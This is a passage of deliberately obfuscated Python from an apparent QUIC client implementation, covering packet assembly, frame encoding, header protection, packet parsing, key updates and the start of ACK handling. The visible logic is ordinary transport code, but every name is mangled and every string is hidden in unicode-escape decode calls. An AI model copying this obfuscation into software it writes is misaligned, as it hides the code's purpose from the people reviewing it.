        O0_var_1353 = self.crypto_send[O0_var_1347]
        if O0_var_1353.pending and O0_var_1348 > 16:
            O0_var_1354 = O0_var_1353.take(O0_var_1348 - 12)
            O0_var_1351 = bytes([QUIC_FRAME[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')]]) + O0_fn_32(O0_var_1354[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')]) + O0_fn_32(O0_var_1354[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]) + O0_var_1354[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')]
            O0_var_1349.append(O0_var_1351)
            O0_var_1348 -= len(O0_var_1351)
            O0_var_1350[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')] = O0_var_1354
        if O0_var_1347 == QUIC_EPOCH_APPLICATION:
            self._credit_frames(O0_var_1349, O0_var_1348)
            self._stream_frames(O0_var_1349, O0_var_1350, min(O0_var_1348, max(0, self._send_window() - self._in_flight_bytes())))
        if O0_var_1347 == QUIC_EPOCH_APPLICATION and self.closing:
            O0_var_1355 = (self.close_reason or codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape')).encode()[:64]
            O0_var_1349.append(bytes([QUIC_FRAME[codecs.decode('\\u0061\\u0070\\u0070\\u006c\\u0069\\u0063\\u0061\\u0074\\u0069\\u006f\\u006e\\u005f\\u0063\\u006c\\u006f\\u0073\\u0065', 'unicode_escape')]]) + O0_fn_32(0) + O0_fn_32(0) + O0_var_1355)
            O0_var_1350[codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0069\\u006e\\u0067', 'unicode_escape')] = True
        elif O0_var_1347 == QUIC_EPOCH_APPLICATION and self.ping_pending:
            O0_var_1349.append(bytes([QUIC_FRAME[codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')]]))
            self.ping_pending = False
            O0_var_1350[codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')] = True
        if not O0_var_1349:
            return None
        O0_var_1356 = b''.join(O0_var_1349)
        if O0_var_1347 == QUIC_EPOCH_INITIAL and (not self.handshake_complete):
            O0_var_1357 = QUIC_MIN_INITIAL - self._header_overhead(O0_var_1347) - len(O0_var_1356)
            if O0_var_1357 > 0:
                O0_var_1356 += bytes(O0_var_1357)
        O0_var_1358 = self.pn_send[O0_var_1347]
        self.pn_send[O0_var_1347] += 1
        O0_var_1359 = self.app_send_keys[self.app_key_phase] if O0_var_1347 == QUIC_EPOCH_APPLICATION else self.keys[O0_var_1347][codecs.decode('\\u0073\\u0065\\u006e\\u0064', 'unicode_escape')]
        O0_var_1360 = self._header(O0_var_1347, QUIC_PN_LEN + len(O0_var_1356) + 16, O0_var_1358)
        O0_var_1361 = O0_var_1360[codecs.decode('\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072', 'unicode_escape')] + O0_var_1360[codecs.decode('\\u0070\\u006e\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')]
        O0_var_1362 = O0_var_1361 + O0_var_1359.seal(O0_var_1358, O0_var_1361, O0_var_1356)
        O0_var_1363 = _quic_apply_protection(O0_var_1359, O0_var_1362, O0_var_1360[codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape')], O0_var_1360[codecs.decode('\\u006c\\u006f\\u006e\\u0067', 'unicode_escape')])
        if O0_var_1363 is None:
            self._fail(codecs.decode('\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074\\u0020\\u0074\\u006f\\u006f\\u0020\\u0073\\u006d\\u0061\\u006c\\u006c\\u0020\\u0066\\u006f\\u0072\\u0020\\u0068\\u0065\\u0061\\u0064\\u0065\\u0072\\u0020\\u0070\\u0072\\u006f\\u0074\\u0065\\u0063\\u0074\\u0069\\u006f\\u006e\\u0020\\u0073\\u0061\\u006d\\u0070\\u006c\\u0065', 'unicode_escape'))
            return None
        return {codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape'): O0_var_1347, codecs.decode('\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074', 'unicode_escape'): O0_var_1363, codecs.decode('\\u0070\\u006e', 'unicode_escape'): O0_var_1358, codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape'): O0_var_1350, codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0065\\u006c\\u0069\\u0063\\u0069\\u0074\\u0069\\u006e\\u0067', 'unicode_escape'): bool(O0_var_1350[codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')] or O0_var_1350[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')] or O0_var_1350[codecs.decode('\\u0070\\u0069\\u006e\\u0067', 'unicode_escape')] or O0_var_1350[codecs.decode('\\u0063\\u006c\\u006f\\u0073\\u0069\\u006e\\u0067', 'unicode_escape')] or O0_var_1350[codecs.decode('\\u006f\\u006e\\u0065\\u005f\\u006f\\u0066\\u0066', 'unicode_escape')])}

    def _credit_frames(self, O0_var_1364, O0_var_1365):
        if self.credit_max_data and O0_var_1365 > 12:
            O0_var_1364.append(bytes([QUIC_FRAME[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')]]) + O0_fn_32(self.local_max_data))
            self.credit_max_data = False
        for O0_var_1366 in list(self.credit_ready):
            if O0_var_1365 < 20:
                break
            O0_var_1364.append(bytes([QUIC_FRAME[codecs.decode('\\u006d\\u0061\\u0078\\u005f\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u005f\\u0064\\u0061\\u0074\\u0061', 'unicode_escape')]]) + O0_fn_32(O0_var_1366.id) + O0_fn_32(O0_var_1366.local_limit))
            self.credit_ready.remove(O0_var_1366)

    def _peer_stream_limit(self, O0_var_1367):
        if O0_var_1367.peer_limit:
            return O0_var_1367.peer_limit
        return self.peer_stream_remote if O0_var_1367.initiator == codecs.decode('\\u006c\\u006f\\u0063\\u0061\\u006c', 'unicode_escape') else self.peer_stream_local

    def _stream_frames(self, O0_var_1368, O0_var_1369, O0_var_1370):
        for O0_var_1371 in list(self.send_ready):
            if O0_var_1370 < 24:
                break
            O0_var_1372 = min(self.peer_max_data - self.connection_sent, self._peer_stream_limit(O0_var_1371) - O0_var_1371.sent_end)
            if O0_var_1372 <= 0:
                break
            O0_var_1373 = O0_var_1371.send.take(min(O0_var_1370 - 20, O0_var_1372))
            if O0_var_1373 is None:
                if O0_var_1371.send.take_fin():
                    O0_var_1368.append(bytes([QUIC_FRAME[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')] | 4 | 2 | 1]) + O0_fn_32(O0_var_1371.id) + O0_fn_32(len(O0_var_1371.send.data)) + O0_fn_32(0))
                    O0_var_1369[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')].append({codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'): O0_var_1371, codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): len(O0_var_1371.send.data), codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): 0, codecs.decode('\\u0066\\u0069\\u006e', 'unicode_escape'): True})
                elif O0_var_1371 in self.send_ready:
                    self.send_ready.remove(O0_var_1371)
                continue
            O0_var_1374 = O0_var_1373[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1373[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] >= len(O0_var_1371.send.data)
            O0_var_1375 = 4 | 2 | (1 if O0_var_1374 and O0_var_1371.send.fin else 0)
            O0_var_1368.append(bytes([QUIC_FRAME[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape')] | O0_var_1375]) + O0_fn_32(O0_var_1371.id) + O0_fn_32(O0_var_1373[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')]) + O0_fn_32(O0_var_1373[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')]) + O0_var_1373[codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')])
            O0_var_1369[codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')].append({codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d', 'unicode_escape'): O0_var_1371, codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1373[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')], codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1373[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')], codecs.decode('\\u0066\\u0069\\u006e', 'unicode_escape'): O0_var_1374 and O0_var_1371.send.fin, codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1373[codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape')]})
            O0_var_1376 = max(0, O0_var_1373[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1373[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] - O0_var_1371.sent_end)
            O0_var_1371.sent_end = max(O0_var_1371.sent_end, O0_var_1373[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1373[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')])
            self.connection_sent += O0_var_1376
            if O0_var_1371.send.idle() and O0_var_1371 in self.send_ready:
                self.send_ready.remove(O0_var_1371)

    def _transmit(self, O0_var_1377):
        if self.sock is None or self.closed:
            return
        try:
            self.sock.sendto(O0_var_1377[codecs.decode('\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')], self._send_addr)
        except OSError as exc:
            self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0073\\u0065\\u006e\\u0064\\u0020\\u0066\\u0061\\u0069\\u006c\\u0065\\u0064\\u003a\\u0020\\u0025\\u0073', 'unicode_escape'), exc)
        self.stats[codecs.decode('\\u0074\\u0078', 'unicode_escape')] += 1
        self.stats[codecs.decode('\\u0074\\u0078\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')] += len(O0_var_1377[codecs.decode('\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')])
        if O0_var_1377[codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape')] == QUIC_EPOCH_INITIAL:
            self.initial_sent += 1
        if O0_var_1377[codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape')] == QUIC_EPOCH_HANDSHAKE and (not self.crypto_send[QUIC_EPOCH_HANDSHAKE].pending):
            self.finished_sent = True
        if O0_var_1377[codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0065\\u006c\\u0069\\u0063\\u0069\\u0074\\u0069\\u006e\\u0067', 'unicode_escape')]:
            O0_var_1378 = O0_var_1377[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')] is not None and O0_var_1377[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')].get(codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape')) is True or any((O0_var_1379.get(codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape')) is True for O0_var_1379 in O0_var_1377[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')]))
            self.in_flight[O0_var_1377[codecs.decode('\\u0065\\u0070\\u006f\\u0063\\u0068', 'unicode_escape')]].append({codecs.decode('\\u0070\\u006e', 'unicode_escape'): O0_var_1377[codecs.decode('\\u0070\\u006e', 'unicode_escape')], codecs.decode('\\u0074\\u0069\\u006d\\u0065', 'unicode_escape'): time.time() * 1000, codecs.decode('\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape'): len(O0_var_1377[codecs.decode('\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074', 'unicode_escape')]), codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape'): O0_var_1377[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][codecs.decode('\\u0063\\u0072\\u0079\\u0070\\u0074\\u006f', 'unicode_escape')], codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape'): O0_var_1377[codecs.decode('\\u006d\\u0065\\u0074\\u0061', 'unicode_escape')][codecs.decode('\\u0073\\u0074\\u0072\\u0065\\u0061\\u006d\\u0073', 'unicode_escape')], codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0061\\u006e\\u0073\\u006d\\u0069\\u0074\\u0074\\u0065\\u0064', 'unicode_escape'): O0_var_1378})
            self.last_eliciting = time.time() * 1000

    def _on_datagram(self, message):
        self.stats[codecs.decode('\\u0072\\u0078', 'unicode_escape')] += 1
        self.stats[codecs.decode('\\u0072\\u0078\\u005f\\u0062\\u0079\\u0074\\u0065\\u0073', 'unicode_escape')] += len(message)
        self.last_received = time.time() * 1000
        O0_var_1380 = 0
        while O0_var_1380 < len(message):
            O0_var_1381 = message[O0_var_1380]
            if not O0_var_1381 & 128:
                self._handle_short(message[O0_var_1380:])
                return
            O0_var_1382 = message[O0_var_1380:]
            O0_var_1383 = self._parse_long(O0_var_1382)
            if O0_var_1383 is None:
                return
            if O0_var_1383[codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')] != QUIC_VERSION:
                self.log.debug(codecs.decode('\\u0072\\u0078\\u0020\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u0020\\u006e\\u0065\\u0067\\u006f\\u0074\\u0069\\u0061\\u0074\\u0069\\u006f\\u006e\\u0020\\u006f\\u0072\\u0020\\u0075\\u006e\\u006b\\u006e\\u006f\\u0077\\u006e\\u0020\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e\\u0020\\u0025\\u0023\\u0078', 'unicode_escape'), O0_var_1383[codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape')])
                return
            if O0_var_1383[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')] == 3:
                self._handle_retry(O0_var_1383)
                return
            O0_var_1384 = min(len(O0_var_1382), O0_var_1383[codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape')] + O0_var_1383[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')])
            self._handle_long(O0_var_1382[:O0_var_1384], O0_var_1383)
            O0_var_1380 += O0_var_1384

    def _parse_long(self, O0_var_1385):
        if len(O0_var_1385) < 7:
            return None
        O0_var_1386 = O0_var_1385[0]
        O0_var_1387 = int.from_bytes(O0_var_1385[1:5], codecs.decode('\\u0062\\u0069\\u0067', 'unicode_escape'))
        O0_var_1388 = (O0_var_1386 & 48) >> 4
        O0_var_1389 = 5
        O0_var_1390 = O0_var_1385[O0_var_1389]
        O0_var_1389 += 1
        if len(O0_var_1385) - O0_var_1389 < O0_var_1390 + 1:
            return None
        O0_var_1391 = O0_var_1385[O0_var_1389:O0_var_1389 + O0_var_1390]
        O0_var_1389 += O0_var_1390
        O0_var_1392 = O0_var_1385[O0_var_1389]
        O0_var_1389 += 1
        if len(O0_var_1385) - O0_var_1389 < O0_var_1392:
            return None
        O0_var_1393 = O0_var_1385[O0_var_1389:O0_var_1389 + O0_var_1392]
        O0_var_1389 += O0_var_1392
        O0_var_1394 = b''
        if O0_var_1388 == 0:
            O0_var_1395 = O0_fn_33(O0_var_1385, O0_var_1389)
            if O0_var_1395 is None:
                return None
            O0_var_1396, O0_var_1389 = (O0_var_1395[0], O0_var_1389 + O0_var_1395[1])
            if len(O0_var_1385) - O0_var_1389 < O0_var_1396:
                return None
            O0_var_1394 = O0_var_1385[O0_var_1389:O0_var_1389 + O0_var_1396]
            O0_var_1389 += O0_var_1396
        if O0_var_1388 == 3:
            return {codecs.decode('\\u0066\\u0069\\u0072\\u0073\\u0074', 'unicode_escape'): O0_var_1386, codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): O0_var_1388, codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_1387, codecs.decode('\\u0064\\u0063\\u0069\\u0064', 'unicode_escape'): O0_var_1391, codecs.decode('\\u0073\\u0063\\u0069\\u0064', 'unicode_escape'): O0_var_1393, codecs.decode('\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'): O0_var_1385[O0_var_1389:len(O0_var_1385) - 16], codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape'): 0, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): 0, codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0079', 'unicode_escape'): True}
        O0_var_1397 = O0_fn_33(O0_var_1385, O0_var_1389)
        if O0_var_1397 is None:
            return None
        O0_var_1398 = O0_var_1397[0]
        O0_var_1389 += O0_var_1397[1]
        return {codecs.decode('\\u0066\\u0069\\u0072\\u0073\\u0074', 'unicode_escape'): O0_var_1386, codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape'): O0_var_1388, codecs.decode('\\u0076\\u0065\\u0072\\u0073\\u0069\\u006f\\u006e', 'unicode_escape'): O0_var_1387, codecs.decode('\\u0064\\u0063\\u0069\\u0064', 'unicode_escape'): O0_var_1391, codecs.decode('\\u0073\\u0063\\u0069\\u0064', 'unicode_escape'): O0_var_1393, codecs.decode('\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape'): O0_var_1394, codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape'): O0_var_1389, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): O0_var_1398, codecs.decode('\\u0072\\u0065\\u0074\\u0072\\u0079', 'unicode_escape'): False}

    def _handle_retry(self, O0_var_1399):
        self.peer_token = bytes(O0_var_1399[codecs.decode('\\u0074\\u006f\\u006b\\u0065\\u006e', 'unicode_escape')])
        self.peer_cid = bytes(O0_var_1399[codecs.decode('\\u0073\\u0063\\u0069\\u0064', 'unicode_escape')])
        self.pn_send[QUIC_EPOCH_INITIAL] = 0
        self.in_flight[QUIC_EPOCH_INITIAL] = []
        self.crypto_send[QUIC_EPOCH_INITIAL].loss()
        self.initial_sent = 0

    def _epoch_for_type(self, O0_var_1400):
        if O0_var_1400 in (0, 1):
            return QUIC_EPOCH_INITIAL
        return QUIC_EPOCH_HANDSHAKE

    def _handle_long(self, O0_var_1401, O0_var_1402):
        O0_var_1403 = self._epoch_for_type(O0_var_1402[codecs.decode('\\u0074\\u0079\\u0070\\u0065', 'unicode_escape')])
        O0_var_1404 = self.keys[O0_var_1403]
        if O0_var_1404 is None or O0_var_1402[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] < QUIC_PN_LEN:
            self.stats[codecs.decode('\\u0064\\u0072\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape')] += 1
            return
        O0_var_1405 = _quic_remove_protection(O0_var_1404[codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape')], O0_var_1401, O0_var_1402[codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape')], True)
        if O0_var_1405 is None:
            self.stats[codecs.decode('\\u0064\\u0072\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape')] += 1
            return
        O0_var_1406, O0_var_1407 = O0_var_1405
        O0_var_1408 = (O0_var_1406[0] & 3) + 1
        O0_var_1409 = _quic_decode_packet_number(max(self.largest_recv[O0_var_1403], 0), O0_var_1408 * 8, O0_var_1407)
        try:
            O0_var_1410 = O0_var_1404[codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape')].open(O0_var_1409, O0_var_1406, O0_var_1401[O0_var_1402[codecs.decode('\\u0070\\u006e\\u005f\\u006f\\u0066\\u0066\\u0073\\u0065\\u0074', 'unicode_escape')] + O0_var_1408:])
        except Exception as exc:
            self.stats[codecs.decode('\\u0064\\u0072\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape')] += 1
            self.log.debug(codecs.decode('\\u0072\\u0078\\u0020\\u0025\\u0064\\u0042\\u0020\\u0025\\u0073\\u0020\\u0075\\u006e\\u0064\\u0065\\u0063\\u0072\\u0079\\u0070\\u0074\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'), len(O0_var_1401), QUIC_EPOCH_NAMES[O0_var_1403])
            return
        if O0_var_1403 == QUIC_EPOCH_INITIAL and O0_var_1402[codecs.decode('\\u0064\\u0063\\u0069\\u0064', 'unicode_escape')] == self.our_cid:
            if not self.handshake_complete and O0_var_1402[codecs.decode('\\u0073\\u0063\\u0069\\u0064', 'unicode_escape')] and (self.peer_cid != O0_var_1402[codecs.decode('\\u0073\\u0063\\u0069\\u0064', 'unicode_escape')]):
                self.peer_cid = bytes(O0_var_1402[codecs.decode('\\u0073\\u0063\\u0069\\u0064', 'unicode_escape')])
                self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u0070\\u0065\\u0065\\u0072\\u0020\\u0063\\u0069\\u0064\\u0020\\u0025\\u0073', 'unicode_escape'), self.peer_cid.hex())
        self._record_received(O0_var_1403, O0_var_1409)
        if O0_var_1403 == QUIC_EPOCH_HANDSHAKE:
            self._discard_epoch(QUIC_EPOCH_INITIAL, codecs.decode('\\u0068\\u0061\\u006e\\u0064\\u0073\\u0068\\u0061\\u006b\\u0065\\u0020\\u0070\\u0061\\u0063\\u006b\\u0065\\u0074\\u0020\\u0072\\u0065\\u0063\\u0065\\u0069\\u0076\\u0065\\u0064', 'unicode_escape'))
        self._handle_frames(O0_var_1410, O0_var_1403)

    def _handle_short(self, O0_var_1411):
        O0_var_1412 = self.keys[QUIC_EPOCH_APPLICATION]
        if O0_var_1412 is None:
            self.stats[codecs.decode('\\u0064\\u0072\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape')] += 1
            return
        if not self.app_recv_gens:
            self.app_recv_gens.append({codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape'): O0_var_1412[codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape')], codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape'): 0})
        O0_var_1413 = 1 + len(self.our_cid)
        O0_var_1414 = [O0_var_1412[codecs.decode('\\u0072\\u0065\\u0063\\u0076', 'unicode_escape')]]
        for O0_var_1415 in self.app_recv_gens:
            if O0_var_1415[codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape')] not in O0_var_1414:
                O0_var_1414.append(O0_var_1415[codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape')])
        O0_var_1416 = self.app_recv_gens[0]
        O0_var_1417 = self.app_recv_gens + [{codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape'): O0_fn_35(O0_var_1416[codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape')]), codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape'): 1 - O0_var_1416[codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape')], codecs.decode('\\u006e\\u0065\\u0078\\u0074', 'unicode_escape'): True}]
        for O0_var_1415 in O0_var_1417:
            O0_var_1418 = O0_var_1414 + [O0_var_1415[codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape')]] if O0_var_1415.get(codecs.decode('\\u006e\\u0065\\u0078\\u0074', 'unicode_escape')) else O0_var_1414
            for O0_var_1419 in O0_var_1418:
                O0_var_1420 = _quic_remove_protection(O0_var_1419, O0_var_1411, O0_var_1413, False)
                if O0_var_1420 is None:
                    continue
                O0_var_1421, O0_var_1422 = O0_var_1420
                O0_var_1423 = (O0_var_1421[0] & 3) + 1
                O0_var_1424 = _quic_decode_packet_number(max(self.largest_recv[QUIC_EPOCH_APPLICATION], 0), O0_var_1423 * 8, O0_var_1422)
                try:
                    O0_var_1425 = O0_var_1415[codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape')].open(O0_var_1424, O0_var_1421, O0_var_1411[O0_var_1413 + O0_var_1423:])
                except Exception:
                    continue
                if O0_var_1415.get(codecs.decode('\\u006e\\u0065\\u0078\\u0074', 'unicode_escape')):
                    self.app_recv_gens.insert(0, {codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape'): O0_var_1415[codecs.decode('\\u006b\\u0065\\u0079\\u0073', 'unicode_escape')], codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape'): O0_var_1415[codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape')]})
                    if len(self.app_recv_gens) > 2:
                        self.app_recv_gens.pop()
                    self.app_key_phase = O0_var_1415[codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape')]
                    self.app_send_keys[O0_var_1415[codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape')]] = O0_fn_35(self.app_send_keys[1 - O0_var_1415[codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape')]], True)
                    self.log.debug(codecs.decode('\\u0071\\u0075\\u0069\\u0063\\u0020\\u006b\\u0065\\u0079\\u0020\\u0070\\u0068\\u0061\\u0073\\u0065\\u0020\\u0025\\u0064\\u0020\\u0075\\u0070\\u0064\\u0061\\u0074\\u0065\\u0064', 'unicode_escape'), O0_var_1415[codecs.decode('\\u0070\\u0068\\u0061\\u0073\\u0065', 'unicode_escape')])
                self._record_received(QUIC_EPOCH_APPLICATION, O0_var_1424)
                self._handle_frames(O0_var_1425, QUIC_EPOCH_APPLICATION)
                return
        self.stats[codecs.decode('\\u0064\\u0072\\u006f\\u0070\\u0070\\u0065\\u0064', 'unicode_escape')] += 1
        self.log.debug(codecs.decode('\\u0072\\u0078\\u0020\\u0025\\u0064\\u0042\\u0020\\u006f\\u006e\\u0065\\u002d\\u0072\\u0074\\u0074\\u0020\\u0075\\u006e\\u0064\\u0065\\u0063\\u0072\\u0079\\u0070\\u0074\\u0061\\u0062\\u006c\\u0065', 'unicode_escape'), len(O0_var_1411))

    def _record_received(self, O0_var_1426, O0_var_1427):
        self.recv_ranges[O0_var_1426] = _ranges_union(self.recv_ranges[O0_var_1426], [{codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape'): O0_var_1427, codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape'): 1}])
        if O0_var_1427 > self.largest_recv[O0_var_1426]:
            self.largest_recv[O0_var_1426] = O0_var_1427
        self.ack_pending[O0_var_1426] = True

    def _apply_ack(self, O0_var_1428, O0_var_1429):
        O0_var_1430 = time.time() * 1000
        O0_var_1431 = 0
        if O0_var_1429 and isinstance(O0_var_1429[-1], dict) and (codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0064\\u0065\\u006c\\u0061\\u0079', 'unicode_escape') in O0_var_1429[-1]):
            O0_var_1431 = O0_var_1429[-1][codecs.decode('\\u0061\\u0063\\u006b\\u005f\\u0064\\u0065\\u006c\\u0061\\u0079', 'unicode_escape')]
            O0_var_1429 = O0_var_1429[:-1]
        O0_var_1432 = self.in_flight[O0_var_1428]
        O0_var_1433 = -1
        for O0_var_1434 in O0_var_1429:
            O0_var_1433 = max(O0_var_1433, O0_var_1434[codecs.decode('\\u0073\\u0074\\u0061\\u0072\\u0074', 'unicode_escape')] + O0_var_1434[codecs.decode('\\u006c\\u0065\\u006e\\u0067\\u0074\\u0068', 'unicode_escape')] - 1)
        O0_var_1435 = []
        O0_var_1436 = 0
        O0_var_1437 = None
        for O0_var_1438 in O0_var_1432:
